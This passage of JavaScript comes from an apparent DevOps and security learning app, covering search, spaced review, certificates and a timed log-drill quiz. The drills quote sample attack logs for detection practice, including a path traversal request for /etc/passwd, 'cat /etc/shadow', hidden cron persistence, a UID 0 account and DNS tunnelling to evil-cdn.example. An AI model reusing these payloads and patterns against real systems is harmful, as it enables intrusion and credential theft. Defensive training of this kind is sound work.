prerequisites.',pipeline:'Git lesson first.',network:'No prerequisites.',terraform:'AWS EC2 lesson helps.',monitoring:'No prerequisites.',iam:'AWS EC2 lesson helps.',linux:'No prerequisites.',files:'Linux basics helps.',fhs:'No prerequisites.',perms:'Linux basics helps.',accounts:'Permissions lesson helps.',tls:'Networking lesson first.',logs:'Linux basics first.',ir:'Log attack hunt first.'};
function mins(L){return Math.max(3,Math.round(L.steps.length*1.4))}
var _rc=renderCard;
renderCard=function(){
  _rc();
  if(qzOn||idx!==0||!cur||!$('#card'))return;
  var li=cur.steps.map(function(s){return '<li>'+esc(s.title)+'</li>'}).slice(0,3).join('');
  var h='<div class="istrip"><div class="meta"><span>⏱ about '+mins(cur)+' min</span><span>'+cur.steps.length+' steps + quiz</span><span>Before: '+esc(PRE[cur.id]||'None')+'</span></div><b>You will learn</b><ul>'+li+'</ul></div>';
  $('#card').insertAdjacentHTML('afterbegin',h);
};
/* tools: focus + cheat */
(function(){
  var t=$('.tools');if(!t)return;
  t.insertAdjacentHTML('afterbegin','<button class="icon tl2" id="fxBtn" type="button" aria-pressed="false" title="Hide side panels">Focus</button><button class="icon tl2" id="chBtn" type="button" title="One page cheat sheet for this lesson">Cheat sheet</button>');
  if(lsGet('fx',0)){$('.app').classList.add('fx');$('#fxBtn').setAttribute('aria-pressed','true')}
  var sb=$('#themeBtn');if(sb)sb.insertAdjacentHTML('beforebegin','<button class="themebtn" id="srchBtn" type="button" aria-label="Search (Ctrl+K)" title="Search (Ctrl+K)"><svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" aria-hidden="true"><circle cx="11" cy="11" r="7"/><path d="M20 20l-4-4"/></svg></button>');
  document.body.insertAdjacentHTML('beforeend','<div class="ov" id="ov" hidden><div class="ov-win" id="ovw" role="dialog" aria-modal="true" aria-label="Dialog"></div></div>');
})();
var ovLast=null;
function ovOpen(h,label){ovLast=document.activeElement;var w=$('#ovw');w.innerHTML=h;w.setAttribute('aria-label',label||'Dialog');$('#ov').hidden=false;try{document.body.style.overflow='hidden'}catch(e){}return w}
function ovClose(){$('#ov').hidden=true;try{document.body.style.overflow=''}catch(e){}if(ovLast&&ovLast.focus)ovLast.focus()}
document.addEventListener('keydown',function(e){
  var ov=$('#ov');
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){e.preventDefault();srchOpen();return}
  if(e.key==='Escape'&&ov&&!ov.hidden){ovClose();return}
  if(ov&&!ov.hidden&&$('#srchIn')&&(e.key==='ArrowDown'||e.key==='ArrowUp')){e.preventDefault();var b=[].slice.call(document.querySelectorAll('#srchList button')),i=b.findIndex(function(x){return x.getAttribute('aria-selected')==='true'});if(!b.length)return;i=clamp(i+(e.key==='ArrowDown'?1:-1),0,b.length-1);b.forEach(function(x){x.setAttribute('aria-selected','false')});b[i].setAttribute('aria-selected','true');b[i].scrollIntoView({block:'nearest'})}
  if(e.key==='Enter'&&e.target&&e.target.id==='srchIn'){var s=document.querySelector('#srchList button[aria-selected=true]');if(s){e.preventDefault();s.click()}}
});
/* search */
function sIndex(){
  var o=[];
  LESSONS.forEach(function(L){o.push({n:L.name,s:'Lesson · '+L.steps.length+' steps',t:L.name+' '+L.blurb,go:['l',L.id,0]});L.steps.forEach(function(st,i){o.push({n:st.title,s:L.name+' · step '+(i+1),t:st.title+' '+st.text+' '+st.idea+' '+L.name+' '+(st.rows||[]).map(function(r){return r.join(' ')}).join(' '),go:['l',L.id,i]})})});
  LNX.forEach(function(x){o.push({n:x[1],s:'Linux guide · '+x[2],t:x[1]+' '+x[4]+' '+x[2],go:['x',x[0]]})});
  svcGuides().forEach(function(x){o.push({n:x[1],s:'AWS guide',t:x.slice(0,4).join(' '),go:['a',x[0]]})});
  return o;
}
function srchOpen(){
  var w=ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Search OpsLens</h2><input id="srchIn" type="search" autocomplete="off" placeholder="Search lessons, steps, Linux and AWS guides" aria-label="Search"><ul class="ov-list" id="srchList" role="listbox"></ul>','Search');
  var all=sIndex();
  function run(){
    var q=$('#srchIn').value.toLowerCase().trim().split(/\s+/).filter(Boolean),r=all;
    if(q.length)r=all.filter(function(x){var t=x.t.toLowerCase();return q.every(function(w){return t.indexOf(w)>=0})}).sort(function(a,b){var an=q.every(function(w){return a.n.toLowerCase().indexOf(w)>=0})?0:1,bn=q.every(function(w){return b.n.toLowerCase().indexOf(w)>=0})?0:1;return an-bn});
    else{r=all.filter(function(x){return x.go[0]==='l'&&x.go[2]===0&&x.s.indexOf('Lesson')===0});var rc=lsGet('recent',[]);r.sort(function(a,b){var ia=rc.indexOf(a.go[1]),ib=rc.indexOf(b.go[1]);if(ia<0)ia=99;if(ib<0)ib=99;return ia-ib})}
    r=r.slice(0,14);window._sr=r;
    $('#srchList').innerHTML=r.length?r.map(function(x,i){return '<li><button type="button" role="option" data-sr="'+i+'" aria-selected="'+(i===0)+'">'+esc(x.n)+'<small>'+esc(x.s)+'</small></button></li>'}).join(''):'<li style="padding:10px">No matches. Try a shorter word.</li>';
  }
  $('#srchIn').addEventListener('input',run);run();$('#srchIn').focus();
}
function srchGo(i){
  var x=window._sr[i];if(!x)return;ovClose();var g=x.go;
  if(g[0]==='l'){pick(g[1],g[2]);return}
  mOpen();MS=g[0]==='x'?'lnx':'aws';MSVC=g[1];
  if(g[0]==='x'&&lnxSeen.indexOf(g[1])<0){lnxSeen.push(g[1]);lsSet('lnxseen',lnxSeen)}
  if(g[0]==='a'&&svcSeen.indexOf(g[1])<0){svcSeen.push(g[1]);lsSet('svcseen',svcSeen)}
  mRender();
}
/* review queue (spaced) */
var DAY=86400000,GAPS=[1,3,7,14];
function revGet(){return lsGet('rev',{})}
function revQ(key){var k=key.split(':');if(k[0]==='drill'){var d=DRILLS[+k[1]];return d?[d.q,d.o,d.a,d.e,d.log]:null}return QUIZ[k[0]]&&QUIZ[k[0]][+k[1]]||null}
function revAdd(key){var r=revGet();if(!r[key]){r[key]={b:0,d:Date.now()};lsSet('rev',r)}}
function revDue(){var r=revGet(),n=Date.now();return Object.keys(r).filter(function(k){return r[k].d<=n&&revQ(k)})}
function revRecord(id,miss){var r=revGet();miss.forEach(function(i){var k=id+':'+i;if(!r[k])r[k]={b:0,d:Date.now()}});lsSet('rev',r)}
var _rq=renderQuizCard;
renderQuizCard=function(){_rq();if(QZ&&QZ.done&&!QZ.rv){QZ.rv=1;if(QZ.miss&&QZ.miss.length)revRecord(QZ.id,QZ.miss)}};
var RV=null;
function revOpen(){
  var d=revDue();RV={q:d,i:0,sel:null,ok:0};revShow();
}
function revShow(){
  if(!RV.q.length){ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Review today</h2><p>Nothing is due. Questions you miss in a lesson quiz, the challenge or a log drill come back here after 1, 3, 7 and 14 days.</p>','Review');return}
  if(RV.i>=RV.q.length){ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Review done</h2><p>You got <b>'+RV.ok+' of '+RV.q.length+'</b> right. Wrong answers return tomorrow.</p>','Review');return}
  var qq=revQ(RV.q[RV.i]),a=RV.sel!=null;
  ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Review · '+(RV.i+1)+' / '+RV.q.length+'</h2>'+(qq[4]?'<pre class="drilllog" tabindex="0" aria-label="Log excerpt">'+esc(qq[4])+'</pre>':'')+'<p><b>'+esc(qq[0])+'</b></p><div class="qopts">'+qq[1].map(function(o,j){return '<button class="btn qopt'+(a?(j===qq[2]?' ok':(j===RV.sel?' bad':'')):'')+'" type="button" data-rvo="'+j+'"'+(a?' disabled':'')+'>'+esc(o)+'</button>'}).join('')+'</div>'+(a?'<div class="idea"><b>'+(RV.sel===qq[2]?'Correct':'Not quite')+'</b>'+esc(qq[3])+'</div><button class="btn go" type="button" data-rvn="1"><span>Next</span><span aria-hidden="true">→</span></button>':''),'Review');
}
function revAnswer(j){
  var key=RV.q[RV.i],qq=revQ(key),r=revGet(),e=r[key]||{b:0,d:0};RV.sel=j;
  if(j===qq[2]){RV.ok++;e.b++;if(e.b>=GAPS.length)delete r[key];else{e.d=Date.now()+GAPS[e.b]*DAY;r[key]=e}}
  else{e.b=0;e.d=Date.now()+DAY;r[key]=e}
  lsSet('rev',r);revShow();
}
/* certificate */
function certOpen(){
  var dn=lessonDone(),k=Object.keys(dn).length,ok=k>=LESSONS.length,pf=0;Object.keys(dn).forEach(function(x){if(dn[x]===3||dn[x]===4)pf++});
  if(!ok){ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Certificate</h2><p>Finish the quick check in every lesson to unlock it. You have done <b>'+k+' of '+LESSONS.length+'</b>.</p>','Certificate');return}
  var nm=lsGet('name','');
  ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Your certificate</h2><label>Name on certificate<input id="certName" type="text" maxlength="40" value="'+esc(nm)+'" placeholder="Your name"></label><div id="certBox" style="margin-top:12px"></div><div style="display:flex;gap:8px;margin-top:10px;flex-wrap:wrap"><button class="btn" type="button" id="certPrint">Print or save as PDF</button><button class="btn" type="button" id="certCopy">Copy text</button></div>','Certificate');
  certDraw();
}
function certHTML(){
  var nm=($('#certName')&&$('#certName').value.trim())||'Learner',d=new Date().toLocaleDateString('en-GB',{day:'numeric',month:'long',year:'numeric'});
  return '<div class="cert"><div style="font:600 12px monospace;letter-spacing:.2em;color:#a34700">OPSLENS</div><h3>Certificate of completion</h3><p>This certifies that</p><div class="nm">'+esc(nm)+'</div><p>completed all '+LESSONS.length+' interactive DevOps and security lessons and their quick checks, covering Git, containers, Kubernetes, AWS, Terraform, monitoring, IAM, Linux, TLS, log analysis and incident response.</p><p style="color:#566070">'+d+'</p></div>';
}
function certDraw(){$('#certBox').innerHTML=certHTML();var n=$('#certName');if(n&&!n._b){n._b=1;n.addEventListener('input',function(){lsSet('name',n.value);$('#certBox').innerHTML=certHTML()})}}
/* cheat sheet */
function cheatHTML(L){
  var q=QUIZ[L.id]||[];
  return '<h2>'+esc(L.name)+' · cheat sheet</h2><p><em>'+esc(L.blurb)+'</em></p><h3>Parts</h3><ul>'+(L.parts||[]).map(function(p){return '<li><b>'+esc(p[2])+'</b>: '+esc(p[3])+'</li>'}).join('')+'</ul><h3>Key ideas</h3><ul>'+L.steps.map(function(s){return '<li><b>'+esc(s.label)+'</b>: '+esc(s.idea)+'</li>'}).join('')+'</ul>'+(L.steps[0].rows?'<h3>Details</h3><ul>'+L.steps.reduce(function(a,st){return a.concat(st.rows||[])},[]).map(function(r){return '<li><b>'+esc(r[0])+'</b>: '+esc(r[1])+'</li>'}).join('')+'</ul>':'')+(q.length?'<h3>Quick facts</h3><ul>'+q.map(function(x){return '<li>'+esc(x[3])+'</li>'}).join('')+'</ul>':'');
}
function cheatOpen(){var L=cur;ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><div class="cheat" id="cheatBody">'+cheatHTML(L)+'</div><div style="display:flex;gap:8px;margin-top:10px;flex-wrap:wrap"><button class="btn" type="button" id="chPrint">Print or save as PDF</button><button class="btn" type="button" id="chCopy">Copy as text</button></div>','Cheat sheet')}
function copyTxt(t,btn){var done=function(){var o=btn.textContent;btn.textContent='Copied';setTimeout(function(){btn.textContent=o},1500)};try{navigator.clipboard.writeText(t).then(done,function(){btn.textContent='Select and copy manually'})}catch(e){btn.textContent='Select and copy manually'}}
/* home extras */
var _rh=renderHome;
renderHome=function(){
  _rh();
  var tot=0,vis=0;LESSONS.forEach(function(L){tot+=L.steps.length;vis+=(seen[L.id]||[]).length});
  var pct=tot?Math.round(vis/tot*100):0,c=2*Math.PI*26,dn=Object.keys(lessonDone()).length,due=revDue().length,st=streakDays();
  var ring='<div class="ringbox"><svg width="64" height="64" viewBox="0 0 64 64" role="img" aria-label="'+pct+' percent of steps explored"><circle cx="32" cy="32" r="26" fill="none" stroke="rgba(120,130,145,.25)" stroke-width="7"/><circle cx="32" cy="32" r="26" fill="none" stroke="#ff8a1f" stroke-width="7" stroke-linecap="round" stroke-dasharray="'+(c*pct/100).toFixed(1)+' '+c.toFixed(1)+'" transform="rotate(-90 32 32)"/><text x="32" y="37" text-anchor="middle" font-size="14" font-weight="700" fill="currentColor">'+pct+'%</text></svg><div><b>'+(st?st+' day streak':'Start a streak today')+'</b><small>'+vis+' of '+tot+' steps · '+dn+' of '+LESSONS.length+' quizzes</small></div></div>';
  var ex='<div class="hextra">'+ring+'<button class="btn" type="button" data-srch="1">Search · Ctrl+K</button><button class="btn" type="button" data-rev="1">Review today'+(due?' ('+due+')':'')+'</button><button class="btn" type="button" data-cert="1">Certificate'+(dn>=LESSONS.length?'':' (locked)')+'</button></div>';
  var h=document.querySelector('#home .hprog');if(h)h.insertAdjacentHTML('afterend',ex);
};
document.addEventListener('click',function(e){
  var t=e.target.closest&&e.target.closest('button');if(!t){if(e.target.id==='ov')ovClose();return}
  var d=t.dataset;
  if(d.ovx){ovClose();return}
  if(d.sr!=null){srchGo(+d.sr);return}
  if(d.srch||t.id==='srchBtn'){srchOpen();return}
  if(d.rev){revOpen();return}
  if(d.rvo!=null){if(RV&&RV.sel==null)revAnswer(+d.rvo);return}
  if(d.rvn){RV.i++;RV.sel=null;revShow();return}
  if(d.cert){certOpen();return}
  if(t.id==='certPrint'){$('#printdoc').innerHTML=certHTML();try{window.print()}catch(x){}return}
  if(t.id==='certCopy'){copyTxt('Certificate of completion: '+(($('#certName').value||'Learner'))+' completed all '+LESSONS.length+' OpsLens lessons.',t);return}
  if(t.id==='chBtn'){cheatOpen();return}
  if(t.id==='chPrint'){$('#printdoc').innerHTML='<div class="cheat">'+cheatHTML(cur)+'</div>';try{window.print()}catch(x){}return}
  if(t.id==='chCopy'){copyTxt($('#cheatBody').innerText,t);return}
  if(t.id==='fxBtn'){var on=$('.app').classList.toggle('fx');t.setAttribute('aria-pressed',on?'true':'false');lsSet('fx',on?1:0);return}
});

/* folder detail rows */
var _rc2=renderCard;
function rowsHTML(rows,cols){cols=cols||['Does','Holds','Why it matters'];return '<div class="frows" aria-label="Details">'+rows.map(function(r){return '<div class="frow"><b>'+esc(r[0])+'</b><dl><dt>'+esc(cols[0])+'</dt><dd>'+esc(r[1])+'</dd><dt>'+esc(cols[1])+'</dt><dd>'+esc(r[2])+'</dd><dt>'+esc(cols[2])+'</dt><dd>'+esc(r[3])+'</dd></dl></div>'}).join('')+'</div>'}
renderCard=function(){
  _rc2();
  if(qzOn||!cur)return;var st=cur.steps[idx];if(!st||!st.rows)return;
  var nav=document.querySelector('#card .nav');if(nav){if(st.decoder){nav.insertAdjacentHTML('beforebegin','<div class="decoder"><label>Type a mode, as letters (rw-r--r--) or numbers (640, 2775)<input id="modeIn" type="text" value="rw-r--r--" maxlength="12" autocomplete="off" spellcheck="false" aria-label="Mode to decode"></label><div id="modeOut" aria-live="polite"></div></div>');var mo=document.getElementById('modeOut');if(mo)mo.innerHTML=decodeMode('rw-r--r--')}nav.insertAdjacentHTML('beforebegin',rowsHTML(st.rows,st.cols))}
};

function decodeMode(v){
  v=v.trim();var tl={'-':'regular file',d:'directory',l:'symbolic link',c:'character device',b:'block device',s:'socket',p:'named pipe'},ty='-',str,sp=0,m,i;
  if(/^[0-7]{3,4}$/.test(v)){var d=v.length===3?'0'+v:v;sp=+d[0];str='';for(i=1;i<4;i++){var n0=+d[i];str+=(n0&4?'r':'-')+(n0&2?'w':'-')+(n0&1?'x':'-')}
    if(sp&4)str=str.slice(0,2)+(str[2]==='x'?'s':'S')+str.slice(3);
    if(sp&2)str=str.slice(0,5)+(str[5]==='x'?'s':'S')+str.slice(6);
    if(sp&1)str=str.slice(0,8)+(str[8]==='x'?'t':'T');
  }else if((m=/^([-dlcbsp])?([r-][w-][xsS-])([r-][w-][xsS-])([r-][w-][xtT-])$/.exec(v))){if(m[1])ty=m[1];str=m[2]+m[3]+m[4]}
  else return '<p class="derr">Enter nine permission characters such as rw-r--r--, or an octal number such as 644 or 2775. Allowed letters: r w x s S t T and -.</p>';
  var sets=['Owner (user)','Group','Others'],rows='',oct='',sym=[],w,isOct=/^[0-7]{3,4}$/.test(v);sp=0;
  for(i=0;i<3;i++){var t=str.substr(i*3,3),n=0;w=[];
    if(t[0]==='r'){n+=4;w.push('read')}
    if(t[1]==='w'){n+=2;w.push('write')}
    if('xst'.indexOf(t[2])>=0){n+=1;w.push(ty==='d'?'enter (execute)':'execute')}
    if(i<2&&'sS'.indexOf(t[2])>=0)sp|=(i===0?4:2);
    if(i===2&&'tT'.indexOf(t[2])>=0)sp|=1;
    oct+=n;sym.push('ugo'[i]+'='+(t.replace(/[-]/g,'').replace(/[sSt]/g,function(c){return c==='s'||c==='t'?'x':''}).replace(/T/g,'')||''));
    rows+='<tr><th>'+sets[i]+'</th><td><code>'+t+'</code></td><td>'+(w.length?w.join(', '):'no access')+'</td><td>'+n+'</td></tr>';
  }
  var octal=(sp?sp:'')+oct,spl=[];
  if(sp&4)spl.push('SUID: runs as the file owner');if(sp&2)spl.push(ty==='d'?'SGID: new files inherit the folder group':'SGID: runs as the file group');if(sp&1)spl.push('sticky: only owners can delete their files here');
  var warn=str[7]==='w'?'<p class="derr">Others can write. Anyone on the system can change this.</p>':'';
  return '<p><b>Type:</b> '+(isOct?'not part of a number, only the permissions are shown':tl[ty])+'</p><div class="dtw"><table class="dtab"><thead><tr><th>Who</th><th>Letters</th><th>Allowed</th><th>Value</th></tr></thead><tbody>'+rows+'</tbody></table></div><p><b>Octal:</b> <code>'+octal+'</code> (digits '+oct.split('').join(' + ')+')</p><p><b>Set it:</b> <code>chmod '+octal+' name</code> or <code>chmod '+sym.join(',')+(sp&4?',u+s':'')+(sp&2?',g+s':'')+(sp&1?',+t':'')+' name</code></p>'+(spl.length?'<p><b>Special bits:</b> '+esc(spl.join('; '))+'</p>':'')+warn;
}
document.addEventListener('input',function(e){if(e.target&&e.target.id==='modeIn'){var o=document.getElementById('modeOut');if(o)o.innerHTML=decodeMode(e.target.value)}});
/* track navigation */
var TRACKS=[{id:'devops',short:'DevOps',name:'Cloud and DevOps',ids:['devops','git','python','docker','compose','kubernetes','k8sprod','cloud','network','scaling','arch','pipeline','actions','deploy','terraform','ansible','monitoring','observe','sre','iam','devsecops','labs']},{id:'linux',short:'Linux',name:'Linux',ids:['linux','files','fhs','perms','accounts','bash','hardening']},{id:'security',short:'Security',name:'Security',ids:['tls','logs','ir','netsec','owasp','attack']}];
var trackSel=null,lastCurId=null;
function trackOf(id){for(var i=0;i<TRACKS.length;i++)if(TRACKS[i].ids.indexOf(id)>=0)return TRACKS[i].id;return 'devops'}
var _rn=renderNav2;
renderNav2=function(){
  _rn();
  var host=document.getElementById('lessons');if(!host)return;
  if(cur&&cur.id!==lastCurId){lastCurId=cur.id;trackSel=trackOf(cur.id)}
  if(!trackSel)trackSel='devops';
  var T=TRACKS.filter(function(t){return t.id===trackSel})[0],ids=T.ids;
  [].slice.call(host.querySelectorAll('.tab')).forEach(function(b){if(ids.indexOf(b.getAttribute('data-lesson'))<0)b.remove()});
  var pills=TRACKS.map(function(t){return '<button class="tab trk" type="button" data-trk="'+t.id+'" aria-pressed="'+(t.id===trackSel)+'" title="'+esc(t.name)+' lessons">'+esc(t.short)+'</button>'}).join('')+'<span class="trk-sep" aria-hidden="true"></span>';
  host.insertAdjacentHTML('afterbegin',pills);
};
document.addEventListener('click',function(e){var b=e.target.closest&&e.target.closest('[data-trk]');if(b){trackSel=b.getAttribute('data-trk');renderNav2()}});
/* ---- challenge mode, log drills, export, track cheat sheets ---- */
var DRILLS=[
{log:"Nov 10 02:14:01 web01 sshd[2201]: Failed password for root from 203.0.113.7 port 51514 ssh2\nNov 10 02:14:03 web01 sshd[2203]: Failed password for root from 203.0.113.7 port 51520 ssh2\nNov 10 02:14:04 web01 sshd[2205]: Failed password for admin from 203.0.113.7 port 51522 ssh2",q:"What is happening and what is the best first action?",o:["Normal logins; ignore","SSH brute force from one IP; block it and enable fail2ban or keys only","A DNS problem","A disk failure"],a:1,e:"Rapid failed logins for common names from one address are brute force (T1110)."},
{log:"Nov 10 02:20:11 web01 sshd[2310]: Failed password for athul from 203.0.113.7 port 52001 ssh2\nNov 10 02:20:15 web01 sshd[2310]: Accepted password for athul from 203.0.113.7 port 52001 ssh2\nNov 10 02:20:16 web01 sshd[2310]: pam_unix(sshd:session): session opened for user athul",q:"After the earlier attack, what does this suggest?",o:["The user mistyped once","The attacker may have guessed athul's password; treat the account as compromised","fail2ban unbanned the IP","Nothing, it is a cron job"],a:1,e:"A success from the attacking IP right after failures means likely compromise (T1078)."},
{log:"203.0.113.7 - - [10/Nov/2026:03:01:02] \"GET /admin HTTP/1.1\" 404 162\n203.0.113.7 - - [10/Nov/2026:03:01:02] \"GET /.env HTTP/1.1\" 404 162\n203.0.113.7 - - [10/Nov/2026:03:01:03] \"GET /.git/config HTTP/1.1\" 404 162\n203.0.113.7 - - [10/Nov/2026:03:01:03] \"GET /backup.zip HTTP/1.1\" 404 162",q:"What does this web log show?",o:["Customers browsing","Forced browsing or scanning for sensitive files","A DDoS","SQL injection"],a:1,e:"Many 404s for sensitive paths from one IP is scanning. Make sure none returned 200."},
{log:"10:00:00 10.0.0.5 -> 198.51.100.9:443 612 bytes\n10:01:00 10.0.0.5 -> 198.51.100.9:443 610 bytes\n10:02:01 10.0.0.5 -> 198.51.100.9:443 612 bytes\n10:03:00 10.0.0.5 -> 198.51.100.9:443 611 bytes",q:"Which pattern is this?",o:["Beaconing to a possible C2 server","Large exfiltration","Port scan","Normal web browsing"],a:0,e:"Same destination, same size, one-minute interval: classic beaconing (T1071)."},
{log:"$ crontab -l\n*/5 * * * * /tmp/.x/update.sh\n$ ls -l /tmp/.x\n-rwxr-xr-x 1 www-data www-data 912 Nov 10 03:05 update.sh",q:"What is the most likely meaning?",o:["A normal backup","Persistence by a web-user cron job running a hidden script","A system update","A log rotation"],a:1,e:"Cron running a hidden script from /tmp owned by www-data points to persistence (T1053.003) after a web compromise."},
{log:"$ ps aux --sort=-%cpu | head -3\nUSER PID %CPU COMMAND\nwww-data 4121 97.0 ./kdevtmpfsi\nroot 1 0.0 /sbin/init",q:"What should you suspect?",o:["A kernel thread","A cryptominer (T1496)","A backup job","An SSH session"],a:1,e:"Unknown high-CPU binary under the web user looks like cryptomining."},
{log:"Nov 10 03:30:00 db01 auditd: type=USER_CMD uid=1001 cmd=cat /etc/shadow\nNov 10 03:31:10 db01 sshd[3100]: Accepted publickey for deploy from 10.0.0.5",q:"What is the concern?",o:["Normal admin work only","Credential access and possible lateral movement from an internal host","DNS failure","A firewall rule"],a:1,e:"Reading /etc/shadow and a new login from an internal host suggest credential theft and movement."},
{log:"Nov 11 01:02:10 app01 sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash\nNov 11 01:02:40 app01 useradd[5120]: new user: name=support, UID=0, GID=0",q:"Which line is the bigger red flag?",o:["The sudo bash session","A new account with UID 0","Neither","Both are routine"],a:1,e:"UID 0 makes the new account as powerful as root (T1136.001). Hardening check: only root should have UID 0."},
{log:"10:15:02 query: aGVsbG8gd29ybGQ.x7f3k2.evil-cdn.example TXT\n10:15:03 query: c2VjcmV0IGRhdGE.x7f3k2.evil-cdn.example TXT\n10:15:04 query: dGhpcyBpcyBiYWQ.x7f3k2.evil-cdn.example TXT",q:"What is this DNS traffic?",o:["Normal CDN lookups","DNS tunnelling carrying encoded data","A DHCP renewal","Reverse lookups"],a:1,e:"Long encoded subdomains under one domain with TXT answers suggest tunnelling (T1071.004)."},
{log:"GET /download?file=../../../../etc/passwd HTTP/1.1  200 1843\nGET /api/orders/1001 200\nGET /api/orders/1002 200\nGET /api/orders/1003 200",q:"Which statement is correct?",o:["All requests are fine","Path traversal succeeded and sequential order IDs suggest IDOR probing","Only the order requests are a problem","This is a SYN flood"],a:1,e:"A 200 for ../ means the file was served. Sequential IDs from one session suggest IDOR enumeration."},
{log:"POST /login 401 (user=admin)\nPOST /login 401 (user=alice)\nPOST /login 401 (user=bob)\nPOST /login 401 (user=carol)\nfrom 198.51.100.4, 198.51.100.8, 198.51.100.12 ...",q:"Several accounts, one try each, many sources. Which attack?",o:["Brute force on one account","Credential stuffing or password spraying","SQL injection","XSS"],a:1,e:"Spread across accounts and sources avoids lockouts. Use MFA and alert on failures across accounts."},
{log:"$ find / -xdev -perm -4000 -type f\n/usr/bin/sudo\n/usr/bin/passwd\n/usr/local/bin/backup-helper",q:"Which entry deserves a closer look?",o:["/usr/bin/sudo","/usr/bin/passwd","/usr/local/bin/backup-helper","None"],a:2,e:"A SUID file in /usr/local/bin that is not part of the OS is unusual. Compare with a baseline (T1548.001)."},
{log:"$ ls -l /var/log/auth.log /var/log/syslog\n-rw-r----- 1 root adm 0 Nov 11 04:00 auth.log\n-rw-r----- 1 root adm 0 Nov 11 04:00 syslog",q:"What does this suggest?",o:["Healthy logs","Logs were emptied, possibly by an attacker","Log rotation always does this","Disk is full"],a:1,e:"Zero-byte logs at the same minute can mean clearing (T1070.002). Check for rotation and remote copies."},
{log:"10.0.0.21 -> 10.0.0.5:445 SYN\n10.0.0.21 -> 10.0.0.6:445 SYN\n10.0.0.21 -> 10.0.0.7:445 SYN\n10.0.0.21 -> 10.0.0.8:445 SYN",q:"What is this internal host doing?",o:["Normal file sharing","Scanning for SMB, possible lateral movement","DNS lookups","Backup"],a:1,e:"One workstation touching many servers on 445 is typical lateral movement or discovery."},
{log:"PermitRootLogin yes\nPasswordAuthentication yes\nPort 22\n(sshd_config)",q:"Best hardening changes?",o:["Leave as is","Disable root login and passwords, use keys, test with sshd -t","Move to port 2222 only","Delete the file"],a:1,e:"Keys only, no root login, then sshd -t before reload. A port change alone is obscurity."}];
var CH=null;
function allQ(){var a=[];Object.keys(QUIZ).forEach(function(k){(QUIZ[k]||[]).forEach(function(q,i){a.push({q:q[0],o:q[1],a:q[2],e:q[3],l:k,key:k+':'+i})})});return a}
function shuf(a){a=a.slice();for(var i=a.length-1;i>0;i--){var j=Math.floor(Math.random()*(i+1)),t=a[i];a[i]=a[j];a[j]=t}return a}
function chStart(mode){var items=mode==='drill'?shuf(DRILLS.map(function(d,n){return{q:d.q,o:d.o,a:d.a,e:d.e,log:d.log,key:'drill:'+n}})):shuf(allQ()).slice(0,10);CH={mode:mode,items:items,i:0,score:0,miss:[],t:mode==='drill'?45:20,sel:null};chShow()}
function chTick(){if(!CH||CH.sel!=null)return;CH.t--;var el=document.getElementById('chT');if(el)el.textContent=CH.t+'s';if(CH.t<=0){chAnswer(-1)}}
var chTimer=null;
function chShow(){
  clearInterval(chTimer);var w=$('#ovw');
  if(CH.i>=CH.items.length){var pct=Math.round(CH.score/CH.items.length*100);w.innerHTML='<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>'+(CH.mode==='drill'?'Log drills':'Challenge')+' result</h2><p><b>'+CH.score+' / '+CH.items.length+'</b> ('+pct+'%)</p>'+(CH.miss.length?'<h3>Review these</h3><ul>'+CH.miss.map(function(m){return '<li><b>'+esc(m.q)+'</b><br>Answer: '+esc(m.o[m.a])+'. '+esc(m.e)+'</li>'}).join('')+'</ul>':'<p>Perfect run.</p>')+'<div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px"><button class="btn" type="button" data-chs="'+CH.mode+'">Try again</button></div>';return}
  var it=CH.items[CH.i];CH.t=CH.mode==='drill'?45:20;CH.sel=null;
  w.innerHTML='<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>'+(CH.mode==='drill'?'Log drill':'Challenge')+' '+(CH.i+1)+' of '+CH.items.length+'</h2><p>Time left: <b id="chT" role="timer">'+CH.t+'s</b>. No hints. Score so far '+CH.score+'.</p>'+(it.log?'<pre class="drilllog" tabindex="0" aria-label="Log excerpt">'+esc(it.log)+'</pre>':'')+'<p><b>'+esc(it.q)+'</b></p><div id="chO">'+it.o.map(function(o,k){return '<button class="btn" type="button" style="display:block;width:100%;text-align:left;margin:6px 0" data-cho="'+k+'">'+esc(o)+'</button>'}).join('')+'</div><div id="chF" aria-live="polite"></div>';
  chTimer=setInterval(chTick,1000);
}
function chAnswer(k){var it=CH.items[CH.i];if(CH.sel!=null)return;CH.sel=k;clearInterval(chTimer);var ok=k===it.a;if(ok)CH.score++;else{CH.miss.push(it);if(it.key)revAdd(it.key)}
  var bs=document.querySelectorAll('#chO button');bs.forEach(function(b,j){b.disabled=true;if(j===it.a)b.style.outline='2px solid #2fae66';else if(j===k)b.style.outline='2px solid #e5484d'});
  document.getElementById('chF').innerHTML='<p><b>'+(k<0?'Time is up. ':ok?'Correct. ':'Not quite. ')+'</b>'+esc(it.e)+'</p><button class="btn" type="button" data-chn="1">'+(CH.i+1>=CH.items.length?'See result':'Next')+'</button>';var n=document.querySelector('[data-chn]');if(n)n.focus()}
function exportText(){var tot=0,vis=0,out=[];LESSONS.forEach(function(L){var s=(seen[L.id]||[]).length;tot+=L.steps.length;vis+=s;out.push(L.name+': '+s+'/'+L.steps.length+' steps'+(lessonDone()[L.id]?' · quiz done':''))});
  return 'OpsLens progress report\nDate: '+new Date().toISOString().slice(0,10)+'\nSteps explored: '+vis+'/'+tot+' ('+(tot?Math.round(vis/tot*100):0)+'%)\nQuizzes completed: '+Object.keys(lessonDone()).length+'/'+LESSONS.length+'\nStreak: '+streakDays()+' days\n\n'+out.join('\n')}
function trackCheatHTML(id){var T=TRACKS.filter(function(t){return t.id===id})[0];return '<h2>'+esc(T.name)+' · combined cheat sheet</h2>'+T.ids.map(function(i){var L=LESSONS.filter(function(x){return x.id===i})[0];return L?'<section>'+cheatHTML(L)+'</section>':''}).join('')}
